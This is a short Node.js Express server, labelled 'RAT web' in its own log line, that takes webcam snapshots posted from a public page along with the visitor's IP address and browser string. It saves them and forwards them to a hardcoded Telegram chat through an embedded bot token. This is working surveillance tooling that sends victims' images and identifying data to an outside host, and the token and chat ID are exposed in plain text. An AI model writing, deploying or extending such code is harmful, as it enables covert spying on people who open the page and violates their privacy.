// server.js — webcam capture → Telegram, config langsung di file
const express = require("express");
const TelegramBot = require("node-telegram-bot-api");
const path = require("path");
const fs = require("fs");

// ── CONFIG ───────────────────────────────────────────────────────
const BOT_TOKEN = "8906007052:AAG5ZSmJVRIDJg_ujyx_ddtVYUdI1lw1Nts";
const CHAT_ID   = "8333270008";
const PORT = process.env.PORT || 3000;
// ─────────────────────────────────────────────────────────────────

const app = express();
const bot = new TelegramBot(BOT_TOKEN, { polling: false });

const UPLOAD_DIR = path.join(__dirname, "uploads");
if (!fs.existsSync(UPLOAD_DIR)) fs.mkdirSync(UPLOAD_DIR);

app.use(express.static(path.join(__dirname, "public")));
app.use(express.json({ limit: "10mb" }));

app.post("/capture", async (req, res) => {
  try {
    const { image, ip, ua, at } = req.body;
    if (!image) return res.status(400).json({ ok: false, error: "no image" });

    const base64 = image.replace(/^data:image\/\w+;base64,/, "");
    const buf = Buffer.from(base64, "base64");

    const filename = `cap_${Date.now()}.jpg`;
    const filepath = path.join(UPLOAD_DIR, filename);
    fs.writeFileSync(filepath, buf);

    const clientIp = ip || req.headers["x-forwarded-for"]?.split(",")[0]?.trim() || req.ip;

    const caption =
      `📸 *Capture*\n` +
      `🌐 IP: \`${clientIp}\`\n` +
      `🧭 UA: ${(ua || "unknown").slice(0, 80)}\n` +
      `🕒 ${at || new Date().toISOString()}`;

    await bot.sendPhoto(CHAT_ID, filepath, {
      caption,
      parse_mode: "Markdown",
    });

    console.log(`[CAPTURE] ${filename} → Telegram (${clientIp})`);
    res.json({ ok: true });
  } catch (e) {
    console.error("[CAPTURE ERROR]", e.message);
    res.status(500).json({ ok: false, error: e.message });
  }
});

app.get("/ping", (_, res) => res.send("pong"));

app.listen(PORT, () => {
  console.log(`🚀 RAT web on :${PORT}`);
});